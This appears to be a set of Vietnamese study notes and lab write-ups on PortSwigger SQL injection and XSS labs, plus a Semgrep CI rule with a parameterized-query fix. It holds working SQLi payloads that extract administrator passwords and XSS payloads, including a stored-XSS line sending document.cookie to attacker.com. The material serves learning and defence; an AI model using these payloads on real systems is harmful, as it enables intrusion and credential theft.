*   **Payload thực thi:** `'+OR+1=1--` (tương đương `' OR 1=1--`)
*   **Cách thức hoạt động:**
    1. Dấu `'` đóng sớm chuỗi `category`.
    2. Mệnh đề `OR 1=1` luôn đúng, khiến điều kiện WHERE trả về True cho tất cả các bản ghi.
    3. Dấu `--` comment (vô hiệu hóa) điều kiện `AND released = 1` phía sau để tránh lỗi cú pháp.
*   **Kết quả:** Hệ thống hiển thị toàn bộ sản phẩm trong Database, bao gồm cả các mục "Unreleased".

---

## Lab 2: SQL injection UNION attack, determining the number of columns returned by the query

*   **Mức độ:** Practitioner
*   **Mục tiêu:** Xác định số lượng cột mà truy vấn gốc trả về bằng kỹ thuật UNION attack.
*   **Điểm yếu (Vulnerability):** Tham số `category` cho phép chèn lệnh `UNION` để gộp kết quả với một truy vấn thứ hai.
*   **Payload thực thi:** `'+UNION+SELECT+NULL,NULL,NULL--` (tương đương `' UNION SELECT NULL,NULL,NULL--`)
*   **Cách thức hoạt động (Quy trình dò):**
    *   Sử dụng giá trị `NULL` vì nó khớp với mọi kiểu dữ liệu, giúp loại trừ lỗi Data Type.
    *   Thử tiêm số lượng `NULL` tăng dần:
        *   `' UNION SELECT NULL--` ❌ (Internal Server Error -> Sai số lượng cột)
        *   `' UNION SELECT NULL,NULL--` ❌ (Lỗi)
        *   `' UNION SELECT NULL,NULL,NULL--` ✅ (Web load bình thường)
*   **Bài học kinh nghiệm (Lessons Learned):** 
    *   Ghi nhận số lượng cột của truy vấn gốc là **3 cột**.
    *   Cần đặc biệt chú ý lỗi chính tả khi viết payload. Một lỗi typo nhỏ (như viết nhầm thành `SELLECT`) cũng sẽ trả về HTTP 500 Internal Server Error, dễ gây nhầm lẫn với lỗi sai số lượng cột.
# PortSwigger Write-up: SQL Injection UNION Attacks

## 1. Lab: SQL injection UNION attack, finding a column containing text
**Mục tiêu:** Dò tìm vị trí cột có kiểu dữ liệu văn bản (Text) và in ra chuỗi hệ thống yêu cầu.

*   **Bước 1: Xác định số lượng cột** 
    Sử dụng payload bơm giá trị `NULL` cho đến khi máy chủ trả về mã `200 OK`. 
    *Payload:* `'+UNION+SELECT+NULL,NULL,NULL--` (Xác định được bảng có 3 cột).
*   **Bước 2: Dò tìm cột chứa Text** 
    Lần lượt thay `NULL` bằng một chuỗi ký tự bất kỳ (vd: `'abcdef'`) vào từng vị trí để kiểm tra. Cột nào trả về `200 OK` là cột nhận Text.
    *Payload kiểm tra cột 2:* `'+UNION+SELECT+NULL,'abcdef',NULL--`
*   **Bước 3: Khai thác** 
    Thay thế chuỗi `'abcdef'` bằng chuỗi ngẫu nhiên mà đề bài yêu cầu và gửi request để hoàn thành Lab.

---

## 2. Lab: SQL injection UNION attack, retrieving data from other tables
**Mục tiêu:** Trích xuất `username` và `password` từ bảng `users` để đăng nhập tài khoản `administrator`.

*   **Bước 1: Xác định cấu trúc bảng** 
    Dò `NULL` và phát hiện truy vấn gốc trả về **2 cột**.
*   **Bước 2: Kiểm tra kiểu dữ liệu** 
    Thử nghiệm với `'+UNION+SELECT+'a','b'--` và nhận mã `200 OK`, chứng tỏ cả 2 cột đều nhận dữ liệu Text.
*   **Bước 3: Trích xuất dữ liệu** 
    Thay chuỗi kiểm tra bằng tên cột mục tiêu (`username`, `password`) và chỉ định bảng (`users`).
    *Payload:* `'+UNION+SELECT+username,password+FROM+users--`
*   **Bước 4: Hoàn thành** 
    Giao diện web trả về danh sách tài khoản. Lấy mật khẩu của `administrator` và tiến hành đăng nhập.

---

## 3. Lab: SQL injection UNION attack, retrieving multiple values in a single column
**Mục tiêu:** Trích xuất cả `username` và `password`, nhưng truy vấn gốc chỉ có **1 cột** hỗ trợ kiểu Text.

*   **Bước 1: Xác định cấu trúc và giới hạn** 
    Dò `NULL` phát hiện truy vấn trả về 2 cột, nhưng khi test `'a'` thì chỉ có **cột thứ 2** là nhận kiểu Text.
    *Payload khung:* `'+UNION+SELECT+NULL,'[Chỗ_trống_nhận_Text]'--`
*   **Bước 2: Kỹ thuật nối chuỗi (String Concatenation)** 
    Sử dụng toán tử `||` (chuẩn PostgreSQL/Oracle) để gộp 2 trường dữ liệu vào chung 1 cột. Kẹp thêm ký tự `~` để dễ dàng tách chuỗi bằng mắt thường.
    *Cú pháp:* `username || '~' || password`
*   **Bước 3: Trích xuất dữ liệu** 
    Bơm cú pháp nối chuỗi vào vị trí cột thứ 2.
    *Payload:* `'+UNION+SELECT+NULL,username||'~'||password+FROM+users--`
*   **Bước 4: Hoàn thành** 
    Giao diện trả về kết quả dạng `administrator~[mật_khẩu]`. Trích xuất phần mật khẩu sau dấu `~` và đăng nhập.
# Tổng hợp Write-up: Blind SQL Injection 

Tài liệu này tóm tắt phương pháp luận, giải phẫu payload và các lưu ý quan trọng khi khai thác Blind SQL Injection (SQLi mù) qua hai kỹ thuật: Phản hồi có điều kiện (Boolean-based) và Lỗi có điều kiện (Error-based).

---

## Lab 1: Blind SQLi with Conditional Responses (Boolean-based)

**Mục tiêu:** Ứng dụng trả về nội dung khác nhau (chữ "Welcome back") dựa trên kết quả của truy vấn SQL (ĐÚNG hoặc SAI).

### Giải phẫu Payload
`TrackingId=xyz' AND (SELECT SUBSTRING(password,§1§,1) FROM users WHERE username='administrator')='§a§'--`

**Ý nghĩa câu lệnh:**
*   `'`: Đóng chuỗi chứa giá trị TrackingId ban đầu.
*   `AND`: Toán tử logic. Toàn bộ câu lệnh chỉ ĐÚNG khi cả 2 vế (TrackingId tồn tại VÀ Mật khẩu khớp) đều ĐÚNG.
*   `SUBSTRING(chuỗi, vị_trí, số_lượng)`: Hàm cắt chuỗi để lấy từng ký tự ra so sánh.
*   `--`: Ký hiệu comment, vô hiệu hóa toàn bộ phần code thừa phía sau của máy chủ để tránh lỗi cú pháp.

**Cách khai thác (Burp Suite Intruder):**
1. Bắt gói tin `GET /` chứa cookie mới nhất.
2. Đẩy sang Intruder, dùng kiểu **Cluster bomb**.
3. Cài 2 biến mục tiêu: `§1§` (Vị trí: Numbers 1-20) và `§a§` (Ký tự: Brute forcer a-z0-9).
4. Thiết lập **Grep - Match** để bắt chữ `Welcome back`. Các gói tin có chữ này chính là ký tự đúng.

---

## Lab 2: Blind SQLi with Conditional Errors (Error-based trên Oracle)

**Mục tiêu:** Ứng dụng không thay đổi giao diện, nhưng nếu ép CSDL bị lỗi (ví dụ: chia cho 0), ứng dụng sẽ trả về mã `500 Internal Server Error`. Nếu không lỗi, trả về `200 OK`. Hệ quản trị CSDL là **Oracle**.

### Giải phẫu Payload
`TrackingId=xyz' || (SELECT CASE WHEN (SUBSTR(password,§1§,1)='§a§') THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '`

**Ý nghĩa câu lệnh:**
*   `' || ... || '`: Kỹ thuật nối chuỗi (String Concatenation) trong Oracle. Dấu nháy đơn đầu để đóng chuỗi trước, dấu nháy đơn cuối để hứng chuỗi dư thừa phía sau. Đảm bảo cấu trúc SQL hoàn chỉnh.
*   `CASE WHEN (điều_kiện) THEN (hành_động_1) ELSE (hành_động_2) END`: Khối lệnh rẽ nhánh (If/Else).
*   `SUBSTR()`: Hàm cắt chuỗi đặc thù của Oracle.
*   `TO_CHAR(1/0)`: Ép CSDL thực hiện phép toán vô lý (chia cho 0) để tạo lỗi `Divisor is equal to zero`. `TO_CHAR` dùng để ép kiểu dữ liệu đồng nhất với vế `ELSE ''` (chuỗi rỗng).
*   **Logic:** Nếu ký tự đoán ĐÚNG -> Kích hoạt chia cho 0 -> Lỗi 500. Nếu SAI -> Trả về chuỗi rỗng -> 200 OK.

**Cách khai thác (Burp Suite Intruder):**
1. Test thử bảng ảo `FROM dual` để xác nhận bẫy lỗi 1/0 hoạt động.
2. Dùng Intruder (Cluster bomb) với cấu hình biến tương tự Lab 1.
3. Lọc kết quả bằng cách sắp xếp theo cột **Status code** (tìm mã 500).

---

## ⚠️ Các lỗi thực hành kinh điển cần tránh

1.  **Dùng Cookie "Ôi Thiu" (Phiên làm việc hết hạn):**
    *   *Triệu chứng:* Chạy Intruder hàng ngàn gói tin nhưng không có kết quả nào ĐÚNG (0 hit).
    *   *Nguyên nhân:* Mệnh đề `AND` yêu cầu vế trước phải ĐÚNG. Nếu dùng `TrackingId` cũ không còn trên máy chủ, vế trước SAI, dẫn đến toàn bộ payload bị đánh giá SAI dù có đoán trúng mật khẩu.
    *   *Khắc phục:* Luôn F5 trình duyệt và bắt lại gói tin mới nhất trước khi đưa vào Intruder.
2.  **Lỗi Dấu Nháy (Syntax Error):**
    *   *Triệu chứng:* Máy chủ luôn trả về lỗi 500 bất kể điều kiện (1=1 hay 1=2).
    *   *Nguyên nhân:* Thiếu dấu nháy đơn `'` ở đầu hoặc cuối khi dùng cấu trúc `||`.
    *   *Khắc phục:* Đảm bảo kiểm tra kỹ cấu trúc đóng mở chuỗi `' || (lệnh) || '`.
3.  **Bắt Nhầm Gói Tin:**
    *   *Triệu chứng:* Server báo lỗi Protocol Error (400 Bad Request) hoặc không phản hồi.
    *   *Nguyên nhân:* Bắt nhầm các gói tin tải ngầm như `Upgrade: websocket` hoặc file tĩnh (CSS/JS) thay vì gói tin tải trang chủ HTML (`GET /`).
    *   *Khắc phục:* Nhìn kỹ cột URL và MIME type (phải là HTML, Status 200) trong HTTP History.
# Write-up: Time-Based Blind SQL Injection
**Nền tảng:** PortSwigger Web Security Academy  
**Hệ quản trị CSDL:** PostgreSQL  
**Mục tiêu:** Khai thác lỗ hổng Blind SQL Injection qua tham số Cookie `TrackingId` bằng kỹ thuật đo độ trễ thời gian (Time-based).

---

## 🛠️ Lab 3: Blind SQL injection with time delays
**Mục đích:** Xác nhận lỗ hổng tồn tại bằng cách ép máy chủ CSDL chờ (sleep) 10 giây.

### Các bước thực hiện:
1. **Bắt gói tin:** Dùng Burp Suite bắt request chứa Cookie `TrackingId` và đưa vào tab **Repeater**.
2. **Kỹ thuật sử dụng:** 
   * Dùng `;` để ngắt câu lệnh gốc và tạo một truy vấn mới (Stacked Queries).
   * Phải **mã hóa URL** (`Ctrl + U`) để vượt qua cơ chế phân tách Cookie của máy chủ web (VD: `;` thành `%3b`).
3. **Chèn Payload:**
   ```http
   Cookie: TrackingId=xyz'%3b+SELECT+pg_sleep(10)--
   ```
4. **Xác nhận:** Bấm Send. Nhìn xuống góc dưới cùng bên phải của Repeater, nếu **Response received** hiển thị `~10,000 millis` (10 giây) -> Lỗ hổng tồn tại.

---

## 🚀 Lab 4: Blind SQL injection with time delays and information retrieval
**Mục đích:** Trích xuất mật khẩu của user `administrator` (đã biết dài 20 ký tự) bằng cách đo thời gian phản hồi cho từng chữ cái.

### Các bước thực hiện:
1. **Chuẩn bị Payload:** Gửi request sang **Intruder**. Chọn Attack type là **Cluster bomb** (để chạy 2 vòng lặp: vị trí và ký tự).
2. **Đặt biến (Add `§`):**
   ```http
   Cookie: TrackingId=xyz'%3b+SELECT+CASE+WHEN+(SUBSTRING(password,§1§,1)='§a§')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users+WHERE+username='administrator'--
   ```
   * *Giải thích logic:* Nếu ký tự ở vị trí `§1§` đúng là `§a§` -> Ngủ 10 giây. Nếu sai -> Trả lời ngay lập tức.

3. **Cấu hình Payloads:**
   * **Payload 1 (Vị trí):** Kiểu *Numbers*, Range từ `1` đến `20`, Step `1`.
   * **Payload 2 (Ký tự):** Kiểu *Simple list*, Nhập các chữ cái `a-z` và số `0-9`.
   * ⚠️ **CỰC KỲ QUAN TRỌNG:** Ở mục *Payload Encoding* (dưới cùng tab Payloads), **bỏ tích (uncheck)** ô "URL-encode these characters" để không làm hỏng payload đã mã hóa trước đó.

4. **Thu hoạch kết quả:**
   * Bấm **Start attack**.
   * Bật hiển thị cột **Response received** (Thời gian phản hồi) và sắp xếp từ cao xuống thấp.
   * Tất cả những dòng có thời gian **> 10,000 millis** chính là kết quả đúng. 
   * Dựa vào Payload 1 (vị trí) và Payload 2 (Ký tự) của các dòng đó để ghép lại thành mật khẩu hoàn chỉnh.
# BÁO CÁO KỸ THUẬT (WRITE-UP): Tích hợp SAST Semgrep vào GitHub Actions và Vá lỗi SQL Injection

**Lĩnh vực:** DevSecOps / Web Security
**Mục tiêu:** Xây dựng đường ống CI/CD tự động phát hiện (Detect) và ngăn chặn (Block) mã nguồn chứa lỗ hổng bảo mật, đồng thời thực hiện vá lỗi (Remediation) theo tiêu chuẩn an toàn.

---

## 1. Kiến trúc hệ thống & Môi trường
*   **Nền tảng CI/CD:** GitHub Actions.
*   **Công cụ SAST (Static Application Security Testing):** Semgrep.
*   **Ngôn ngữ & Cơ sở dữ liệu:** Python 3, SQLite3.
*   **Mục tiêu tấn công:** File `app.py` chứa lỗ hổng SQL Injection qua cơ chế nối chuỗi động (`f-string`).

## 2. Tiến trình thực hiện (Workflow)

### Giai đoạn 1: Khởi tạo Pipeline & Khắc phục lỗi cấu hình YAML
**Vấn đề:** Thiết lập đường ống CI/CD ban đầu bằng file `.github/workflows/security-scan.yml` gặp lỗi cú pháp do sử dụng phím Tab để thụt lề.

**Cách giải quyết:** 
Áp dụng tiêu chuẩn quốc tế của cấu hình YAML: Sử dụng **2 dấu cách (spaces)** cho mỗi cấp độ phân cấp. Mã nguồn khởi tạo pipeline tải công cụ Semgrep (sử dụng `returntocorp/semgrep-action@v1`) và chạy trên môi trường `ubuntu-latest`.

### Giai đoạn 2: Hiện tượng False Negative (Bỏ lọt lỗi) của bộ quy tắc mặc định
**Thực trạng:** 
Cấu hình ban đầu sử dụng các bộ quy tắc mặc định là `config: "p/sql-injection"` và sau đó là `config: "p/python"`. Cả hai lần chạy đều trả về kết quả **✅ Success (0 findings)**, dù file `app.py` rõ ràng chứa mã độc:

```python
query = f"SELECT * FROM users WHERE username='{username}'"
cursor.execute(query)
```

**Phân tích nguyên nhân:** 
Các bộ quy tắc cộng đồng của Semgrep dựa trên cơ chế Taint Analysis (phân tích luồng dữ liệu). Do hàm `get_user(username)` là một hàm độc lập, không gắn với các Web Framework (như Flask/Django) để nhận HTTP Request, Semgrep không đánh giá tham số `username` là một "Nguồn độc hại" (Untrusted Source). Hệ quả là quá trình khớp mẫu cây cú pháp (AST) không đánh cờ cảnh báo lỗi này.

### Giai đoạn 3: Xây dựng Custom Rule (Quy tắc tùy chỉnh) đánh chặn lỗ hổng
Để khắc phục hạn chế của bộ quy tắc mặc định, một Custom Rule được định nghĩa trong file `.semgrep.yml` nhằm bắt đích danh hành vi sử dụng `f-string` bên trong hàm `execute()` của SQLite3.

**Nội dung `.semgrep.yml`:**
```yaml
rules:
  - id: python-sqlite3-sqli-custom
    patterns:
      - pattern: $CURSOR.execute(f"...")
    message: "LỖI BẢO MẬT: Phát hiện nối chuỗi f-string trực tiếp trong câu lệnh SQL execute(). Nguy cơ SQL Injection cao!"
    languages: [python]
    severity: ERROR
```
*   `$CURSOR`: Biến đại diện (Metavariable) khớp với mọi tên biến con trỏ cơ sở dữ liệu.
*   `f"..."`: Bắt mọi tham số được định dạng bằng f-string động.
*   `severity: ERROR`: Trả về Exit Code 1 để ép đường ống CI/CD phải sập.

**Kết quả:** 
Cập nhật file `security-scan.yml` để trỏ vào `config: ".semgrep.yml"`. Pipeline lập tức bắt trúng lỗ hổng tại dòng lệnh `cursor.execute(...)` và đánh sập tiến trình với trạng thái **❌ Failure**, ngăn chặn thành công việc triển khai mã lỗi.

### Giai đoạn 4: Vá lỗ hổng triệt để (Remediation)
**Phân tích mã lỗi:**
Mã nguồn cũ sử dụng `cursor.execute(f"SELECT * FROM users WHERE username='{username}'")`. Việc để sót ký tự `f` tạo ra một chuỗi động, cho phép dữ liệu người dùng thay đổi cấu trúc truy vấn SQL (SQL Injection).

**Giải pháp:**
Áp dụng kỹ thuật **Truy vấn tham số hóa (Parameterized Query)**. Tách biệt hoàn toàn cấu trúc lệnh SQL tĩnh và dữ liệu đầu vào.

```python
# Xóa bỏ chữ 'f', sử dụng dấu '?' làm vùng giữ chỗ
cursor.execute("SELECT * FROM users WHERE username=?", (username,))
```
*   Dấu `?` hoạt động như một vùng giữ chỗ an toàn.
*   Dữ liệu `username` được truyền qua Tuple `(username,)`. Bộ điều khiển SQLite sẽ tự động mã hóa giá trị này thành văn bản thuần túy, vô hiệu hóa mọi ký tự SQL độc hại (như `' OR 1=1--`).

**Kết quả cuối cùng:** 
Đường ống CI/CD được kích hoạt lại. Mẫu cú pháp `f-string` không còn tồn tại, Custom Rule xác nhận mã nguồn an toàn. Pipeline kết thúc với trạng thái **✅ Success**.

---

## 3. Bài học rút ra (Key Takeaways)
1. **Sự khắt khe của YAML:** Cấu hình DevSecOps đòi hỏi sự chính xác tuyệt đối về khoảng trắng (2 spaces) thay vì Tab.
2. **Hạn chế của SAST tự động:** Không được tin tưởng hoàn toàn 100% vào các công cụ quét tự động. Lập trình viên/Kỹ sư bảo mật cần hiểu bản chất của mã nguồn để tinh chỉnh (Custom Rule) khi hệ thống bỏ lọt lỗi (False Negative).
3. **Tư duy Shift-Left Security:** Bằng cách đưa Semgrep vào GitHub Actions, các lỗ hổng bảo mật như SQL Injection được phát hiện và ép buộc sửa chữa ngay từ khâu đẩy mã nguồn (Push), tiết kiệm chi phí và rủi ro so với việc phát hiện ở giai đoạn Production. 
4. **Nguyên tắc Phòng thủ SQLi:** Parameterized Queries (Truy vấn tham số hóa) là tiêu chuẩn vàng để vá lỗi SQL Injection, thay vì chỉ cố gắng lọc (filter) hoặc thoát (escape) dữ liệu đầu vào.
# TÀI LIỆU LÝ THUYẾT: CROSS-SITE SCRIPTING (XSS)

**Lĩnh vực:** Web Application Security / OWASP Top 10  
**Mục tiêu:** Nắm vững bản chất lỗ hổng XSS, phân biệt chính xác 3 loại XSS cốt lõi (Reflected, Stored, DOM-based), hiểu tư duy ngữ cảnh (Context) và các nguyên tắc phòng thủ chuẩn.

---

## 1. Bản chất & Tác động của XSS

**Cross-Site Scripting (XSS)** là lỗ hổng bảo mật phía máy khách (**client-side**), xảy ra khi ứng dụng web chèn dữ liệu không đáng tin cậy vào trang web mà không kiểm tra hoặc mã hóa đúng cách, khiến trình duyệt của nạn nhân thực thi mã độc (thường là JavaScript) dưới danh nghĩa của chính trang web hợp pháp đó.

* **So sánh nhanh với SQL Injection:**
  * **SQLi** tấn công vào **Server / Database** (trộn dữ liệu người dùng vào câu lệnh SQL).
  * **XSS** tấn công vào **Trình duyệt của nạn nhân** (trộn dữ liệu người dùng vào mã HTML/JavaScript).
* **Nguyên nhân gốc rễ:** Ứng dụng không tách biệt được **dữ liệu (data)** và **mã thực thi (code)**. Theo chính sách **Same-Origin Policy (SOP)**, trình duyệt tin tưởng mọi đoạn mã xuất phát từ cùng một tên miền, nên nó chạy luôn JavaScript của kẻ tấn công với đầy đủ quyền hạn của nạn nhân trên trang web đó.

### Hậu quả thực tế khi khai thác thành công
1. **Đánh cắp phiên đăng nhập (Session Hijacking):** Đọc `document.cookie` (nếu cookie không bật cờ `HttpOnly`) và gửi về máy chủ của kẻ tấn công để chiếm quyền tài khoản.
2. **Thực hiện hành động trái phép thay nạn nhân:** Ép trình duyệt nạn nhân tự động gửi HTTP Request (đổi mật khẩu, đổi email, chuyển tiền, hoặc tạo tài khoản quản trị mới) bằng chính phiên đăng nhập hiện có.
3. **Lừa đảo tại chỗ (Phishing & Keylogging):** Thay đổi giao diện DOM để tạo form đăng nhập giả ngay trên tên miền thật hoặc ghi lại thao tác bàn phím của người dùng.

---

## 2. Chi tiết 3 loại XSS cốt lõi

### 2.1. Reflected XSS (XSS Phản xạ / Không lưu trữ)
Mã độc nằm ngay trong **HTTP Request hiện tại** và được máy chủ **phản xạ trực tiếp** trở lại trong HTTP Response mà không lưu vào cơ sở dữ liệu.

* **Luồng dữ liệu:** `HTTP Request (chứa payload)` $\rightarrow$ `Server` $\rightarrow$ `HTTP Response` $\rightarrow$ `Trình duyệt thực thi`.
* **Điều kiện khai thác:** Kẻ tấn công phải tạo đường dẫn chứa payload và lừa nạn nhân bấm vào (qua email, tin nhắn, mạng xã hội...).
* **Ví dụ:** Trang tìm kiếm hiển thị lại từ khóa người dùng vừa nhập:
  * URL độc hại:
    ```text
    https://target.com/search?q=<script>alert(document.domain)</script>
    ```
  * HTML trả về từ server:
    ```html
    <p>Kết quả tìm kiếm cho: <script>alert(document.domain)</script></p>
    ```

### 2.2. Stored XSS (XSS Lưu trữ / Bền vững)
Mã độc được kẻ tấn công gửi lên và **lưu trữ vĩnh viễn trên máy chủ** (trong cơ sở dữ liệu, phần bình luận, bài viết, hồ sơ người dùng, nhật ký hệ thống...).

* **Luồng dữ liệu:** `Request độc hại` $\rightarrow$ `Lưu vào Database` $\rightarrow$ `Trả về trong Response cho mọi người truy cập sau`.
* **Điều kiện khai thác:** Không cần lừa nạn nhân bấm vào link lạ. Bất kỳ ai (kể cả Admin) mở trang có chứa dữ liệu đó đều tự động dính mã độc.
* **Ví dụ:** Nội dung bình luận chứa payload:
  ```html
  Bài viết hay quá! <img src=x onerror="fetch('https://attacker.com/?c='+document.cookie)">
  ```
* **Mức độ nguy hiểm:** Cao nhất trong 3 loại vì có thể ảnh hưởng hàng loạt người dùng và dễ tấn công trực tiếp vào tài khoản quản trị viên.

### 2.3. DOM-based XSS (XSS dựa trên DOM)
Lỗ hổng xảy ra **hoàn toàn ở phía trình duyệt (Client-side)**. Đoạn mã JavaScript hợp pháp của trang web đọc dữ liệu từ một nguồn không an toàn (**Source**) và truyền trực tiếp vào một hàm/thuộc tính thực thi nguy hiểm (**Sink**) làm thay đổi cây DOM.

* **Hai khái niệm bắt buộc phải nhớ:**
  * **Source (Nguồn đầu vào kẻ tấn công kiểm soát được):** `location.search`, `location.hash`, `document.URL`, `document.referrer`, `window.name`.
  * **Sink (Điểm thực thi nguy hiểm):** `element.innerHTML`, `document.write()`, `eval()`, `setTimeout()`, `location.href`.
* **Ví dụ:**
  ```javascript
  // URL: https://target.com/welcome#<img src=x onerror=alert(1)>
  const name = decodeURIComponent(window.location.hash.substring(1));
  document.getElementById("greeting").innerHTML = "Xin chào " + name;
  ```
* **Lưu ý quan trọng về đường truyền mạng:** Phần đứng sau dấu `#` (`window.location.hash`) **không bao giờ được trình duyệt gửi lên máy chủ** trong HTTP Request. Do đó, khi phân tích bằng Burp Suite, chỉ kiểm tra HTTP Response sẽ không thấy payload — cần đọc code JavaScript và theo dõi cây DOM trong DevTools (`Inspect Element`) hoặc dùng công cụ **DOM Invader**.

---

## 3. Bảng so sánh 3 loại XSS

| Tiêu chí | Reflected XSS | Stored XSS | DOM-based XSS |
| :--- | :--- | :--- | :--- |
| **Vị trí phát sinh lỗi** | Phía Server (HTTP Response) | Phía Server (Database $\rightarrow$ Response) | Phía Client (JavaScript thao tác DOM) |
| **Lưu trong Database?** | Không | Có | Không |
| **Cách kích hoạt** | Nạn nhân bấm link chứa payload | Nạn nhân chỉ cần mở trang bình thường | Nạn nhân mở link / kích hoạt Source |
| **Dấu hiệu nhận biết khi debug** | Thấy payload trong `View Page Source` / Burp Response | Payload vẫn xuất hiện sau khi tải lại trang (`F5`) | Không có trong `View Page Source`, chỉ xuất hiện trong `Inspect Element` |
| **Mức độ nghiêm trọng** | Trung bình - Cao | Rất cao | Trung bình - Cao |

---

## 4. Tư duy phân tích ngữ cảnh (XSS Contexts)

Không phải lúc nào nhập `<script>alert(1)</script>` cũng hoạt động. Cách viết payload phụ thuộc hoàn toàn vào vị trí dữ liệu rơi vào trong cấu trúc HTML/JS:

| Ngữ cảnh (Context) | Ví dụ đầu ra của trang web | Hướng khai thác & Ví dụ Payload |
| :--- | :--- | :--- |
| **Giữa hai thẻ HTML** | `<p>INPUT</p>` | Chèn trực tiếp thẻ HTML hoặc sự kiện mới:<br>`<script>alert(1)</script>` hoặc `<img src=x onerror=alert(1)>` |
| **Trong thuộc tính thẻ HTML** | `<input type="text" value="INPUT">` | Thoát khỏi dấu ngoặc kép/đơn để chèn sự kiện (ngay cả khi `<`, `>` bị chặn):<br>`" autofocus onfocus="alert(1)` hoặc `"><script>alert(1)</script>` |
| **Bên trong khối `<script>`** | `<script>var user = 'INPUT';</script>` | Đóng chuỗi JavaScript hiện tại và chèn biểu thức thực thi:<br>`'-alert(1)-'` hoặc `';alert(1);//` |
| **Thuộc tính URL (`href`, `src`)** | `<a href="INPUT">Hồ sơ</a>` | Khai thác giao thức thực thi (không cần ký tự `<`, `>`, `"`, `'`):<br>`javascript:alert(1)` |

---

## 5. Nguyên tắc phòng thủ (Remediation)

Mục tiêu cốt lõi là đảm bảo trình duyệt luôn hiểu dữ liệu đầu vào là **văn bản tĩnh**, không bao giờ thực thi như mã lệnh.

### 5.1. Phòng thủ trực tiếp (Primary Defenses)
1. **Context-aware Output Encoding (Mã hóa đầu ra theo ngữ cảnh):**
   * Chuyển đổi các ký tự đặc biệt sang dạng thực thể an toàn trước khi render (ví dụ trong HTML: `<` $\rightarrow$ `&lt;`, `>` $\rightarrow$ `&gt;`, `"` $\rightarrow$ `&quot;`, `'` $\rightarrow$ `&#x27;`, `&` $\rightarrow$ `&amp;`).
   * Với các thuộc tính URL như `href`, cần kiểm tra whitelist giao thức (chỉ cho phép `http://` hoặc `https://`) để chặn `javascript:`.
2. **Sử dụng Safe Sinks trong JavaScript (Chống DOM XSS):**
   * Thay thế `element.innerHTML` bằng **`element.textContent`** (hoặc `innerText`) khi chỉ cần hiển thị văn bản thuần túy.
3. **HTML Sanitization bằng thư viện uy tín:**
   * Khi hệ thống bắt buộc cho phép người dùng nhập thẻ định dạng HTML (như trình soạn thảo blog cho dùng `<b>`, `<i>`, `<p>`), sử dụng thư viện đã qua kiểm chứng như **DOMPurify** thay vì tự viết Regex lọc thủ công.

### 5.2. Phòng thủ chiều sâu (Defense in Depth)
* **Bật cờ `HttpOnly` cho Cookie phiên đăng nhập:** Ngăn JavaScript đọc cookie qua `document.cookie`. *(Lưu ý: `HttpOnly` không vá được lỗi XSS và không ngăn kẻ tấn công ép trình duyệt nạn nhân gửi request trái phép dưới quyền phiên hiện tại).*
* **Thiết lập HTTP Header `Content-Security-Policy` (CSP):** Quy định chặt chẽ nguồn tài nguyên và kịch bản mà trình duyệt được phép tải hoặc thực thi (ví dụ: chặn inline script, chỉ cho phép chạy script từ các tên miền đáng tin cậy hoặc có `nonce` hợp lệ).

---

## 6. Tóm tắt nhanh cho ôn tập & phỏng vấn

* **XSS vs SQLi:** XSS đánh vào trình duyệt nạn nhân; SQLi đánh vào cơ sở dữ liệu máy chủ.
* **Mẹo phân biệt DOM XSS:** Không thấy payload trong `View Page Source`, nhưng thấy khi `Inspect Element`; dữ liệu sau `#` (`location.hash`) không gửi lên Server.
* **Quy tắc vàng khi tìm lỗi:** Luôn kiểm tra dữ liệu rơi vào **ngữ cảnh nào** (HTML body, Attribute, JS string, hay `href`) trước khi chọn payload.
* **Bộ ba phòng thủ chuẩn:** Output Encoding theo ngữ cảnh + dùng `textContent` / `DOMPurify` + kết hợp `HttpOnly` & `CSP`.

# Writeup: Reflected XSS into HTML Context with Nothing Encoded

**Nguồn:** PortSwigger Web Security Academy — Cross-site scripting > Contexts
**Độ khó:** Apprentice
**Loại lỗ hổng:** Reflected XSS (HTML body context)

---

## 1. Mô tả bài lab

Lab này chứa chức năng tìm kiếm phản chiếu trực tiếp giá trị người dùng nhập vào ra HTML body, **không hề áp dụng bất kỳ encoding/sanitization nào**. Đây là dạng XSS cơ bản nhất.

**Yêu cầu để solve lab:** Thực hiện XSS attack gọi được hàm `alert()`.

## 2. Phân tích

Nhập một chuỗi test, ví dụ `<test>`, và kiểm tra response:

```html
<h1>0 search results for '<test>'</h1>
```

Thẻ `<test>` được giữ nguyên, không bị encode thành `&lt;test&gt;` → chứng tỏ ứng dụng không xử lý gì cả trước khi render ra HTML body. Đây là ngữ cảnh HTML thuần (không nằm trong attribute, không nằm trong script).

## 3. Payload

```html
<script>alert(1)</script>
```

Vì không có bất kỳ encoding nào, thẻ `<script>` được chèn thẳng vào DOM và trình duyệt thực thi nội dung bên trong nó ngay khi parse trang.

## 4. Các bước thực hiện

1. Vào ô tìm kiếm của blog.
2. Nhập: `<script>alert(1)</script>`
3. Nhấn Search.
4. Popup `alert(1)` xuất hiện → lab solved.

## 5. Nguyên nhân gốc rễ

Ứng dụng không thực hiện output encoding khi render dữ liệu người dùng vào HTML body — vi phạm nguyên tắc cơ bản nhất của phòng chống XSS.

## 6. Biện pháp khắc phục

- Luôn HTML-encode các ký tự đặc biệt (`<`, `>`, `&`, `"`, `'`) trước khi chèn dữ liệu người dùng vào HTML.
- Sử dụng template engine có auto-escape mặc định (React, Vue, Angular, Jinja2 autoescape, v.v.) thay vì nối chuỗi HTML thủ công.
- Áp dụng Content Security Policy (CSP) như lớp phòng thủ bổ sung.

---

# Writeup: Stored XSS into HTML Context with Nothing Encoded

**Nguồn:** PortSwigger Web Security Academy — Cross-site scripting > Contexts
**Độ khó:** Apprentice
**Loại lỗ hổng:** Stored XSS (HTML body context)

---

## 1. Mô tả bài lab

Khác với reflected XSS, lỗ hổng trong lab này nằm ở chức năng **bình luận (comment)** của blog. Payload được **lưu trữ (stored)** trong database và tự động thực thi mỗi khi có người xem bài viết chứa bình luận đó — kể cả nạn nhân khác, không chỉ người gửi.

**Yêu cầu để solve lab:** Chèn payload vào comment sao cho khi người khác (victim) xem bài viết, `alert()` tự động chạy trên trình duyệt của họ.

## 2. Phân tích

Vào một bài viết blog bất kỳ, tìm form bình luận (thường có các trường: Comment, Name, Email, Website). Gửi comment với nội dung test (ví dụ `<test>`) và kiểm tra:

```html
<p>
  <test>
</p>
```

Thẻ không bị encode → xác nhận trường `Comment` bị lỗi Stored XSS, không áp dụng sanitization nào.

## 3. Payload

```html
<script>alert(1)</script>
```

